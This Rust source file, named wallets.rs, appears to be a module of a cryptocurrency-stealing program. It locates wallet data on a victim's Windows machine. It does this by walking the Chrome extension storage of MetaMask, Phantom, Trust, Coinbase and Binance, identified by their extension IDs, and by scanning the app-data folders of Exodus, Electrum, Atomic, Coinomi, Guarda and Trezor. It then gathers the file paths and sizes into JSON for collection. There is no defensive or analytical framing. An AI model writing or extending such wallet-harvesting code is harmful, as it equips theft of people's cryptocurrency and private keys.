// src/modules/wallets.rs
use crate::utils::b64;
use serde_json::{json, Value};
use std::fs;
use std::path::{Path, PathBuf};

fn appdata() -> PathBuf { dirs::data_dir().unwrap_or_else(|| PathBuf::from(".")) }
fn localappdata() -> PathBuf { dirs::data_local_dir().unwrap_or_else(|| PathBuf::from(".")) }

fn scan_dir(root: &Path) -> Vec<(String, usize)> {
    let mut out = Vec::new();
    fn walk(dir: &Path, out: &mut Vec<(String, usize)>) {
        if let Ok(rd) = fs::read_dir(dir) {
            for e in rd.flatten() {
                let p = e.path();
                if p.is_dir() { walk(&p, out); }
                else if let Ok(m) = fs::metadata(&p) {
                    out.push((p.to_string_lossy().to_string(), m.len() as usize));
                }
            }
        }
    }
    walk(root, &mut out);
    out
}

fn collect_ext(ext_dir: &Path) -> Value {
    if !ext_dir.is_dir() { return json!({"files": []}); }
    let files: Vec<_> = scan_dir(ext_dir).into_iter().map(|(p, s)| json!({"path": p, "size": s})).collect();
    json!({"files": files})
}

fn chromium_ext(browser: &str, ext: &str) -> Value {
    let base = localappdata().join(browser).join("User Data");
    let mut out = Vec::new();
    if let Ok(rd) = fs::read_dir(&base) {
        for e in rd.flatten() {
            let p = e.path().join("Local Extension Settings").join(ext);
            if p.is_dir() {
                let files: Vec<_> = scan_dir(&p).into_iter().map(|(fp, s)| json!({"path": fp, "size": s})).collect();
                out.push(json!({"path": p.to_string_lossy(), "files": files}));
            }
        }
    }
    json!({"browser": browser, "ext": ext, "profiles": out})
}

pub fn metamask() -> Value { chromium_ext("Google/Chrome", "nkbihfbeogaeaoehlefnkodbefgpgknn") }
pub fn phantom() -> Value { chromium_ext("Google/Chrome", "bfnaelmomeimhlpmgjnjophhpkkoljpa") }
pub fn trust() -> Value { chromium_ext("Google/Chrome", "egjidjbpglichdcondbcbdnbeeppgdph") }
pub fn coinbase() -> Value { chromium_ext("Google/Chrome", "hnfanknocfeofbddgcijnmhnfnkdnaad") }
pub fn binance() -> Value { chromium_ext("Google/Chrome", "fhbohimaelbohpjbbldcngcnapndodjp") }
pub fn exodus() -> Value {
    let p = appdata().join("Exodus");
    if p.is_dir() {
        let files: Vec<_> = scan_dir(&p).into_iter().map(|(fp, s)| json!({"path": fp, "size": s})).collect();
        return json!({"files": files});
    }
    json!({"files": []})
}
pub fn electrum() -> Value {
    let p = appdata().join("Electrum");
    if p.is_dir() {
        let files: Vec<_> = scan_dir(&p).into_iter().map(|(fp, s)| json!({"path": fp, "size": s})).collect();
        return json!({"files": files});
    }
    json!({"files": []})
}
pub fn atomic() -> Value {
    let p = appdata().join("atomic");
    if p.is_dir() {
        let files: Vec<_> = scan_dir(&p).into_iter().map(|(fp, s)| json!({"path": fp, "size": s})).collect();
        return json!({"files": files});
    }
    json!({"files": []})
}
pub fn coinomi() -> Value {
    let p = appdata().join("Coinomi");
    if p.is_dir() {
        let files: Vec<_> = scan_dir(&p).into_iter().map(|(fp, s)| json!({"path": fp, "size": s})).collect();
        return json!({"files": files});
    }
    json!({"files": []})
}
pub fn guarda() -> Value {
    let p = appdata().join("Guarda");
    if p.is_dir() {
        let files: Vec<_> = scan_dir(&p).into_iter().map(|(fp, s)| json!({"path": fp, "size": s})).collect();
        return json!({"files": files});
    }
    json!({"files": []})
}
pub fn trezor() -> Value {
    let p = appdata().join("Trezor");
    if p.is_dir() {
        let files: Vec<_> = scan_dir(&p).into_iter().map(|(fp, s)| json!({"path": fp, "size": s})).collect();
        return json!({"files": files});
    }
    json!({"files": []})
}
pub fn all() -> Value {
    json!({
        "metamask": metamask(), "phantom": phantom(), "trust": trust(),
        "coinbase": coinbase(), "binance": binance(),
        "exodus": exodus(), "electrum": electrum(), "atomic": atomic(),
        "coinomi": coinomi(), "guarda": guarda(), "trezor": trezor(),
    })
}
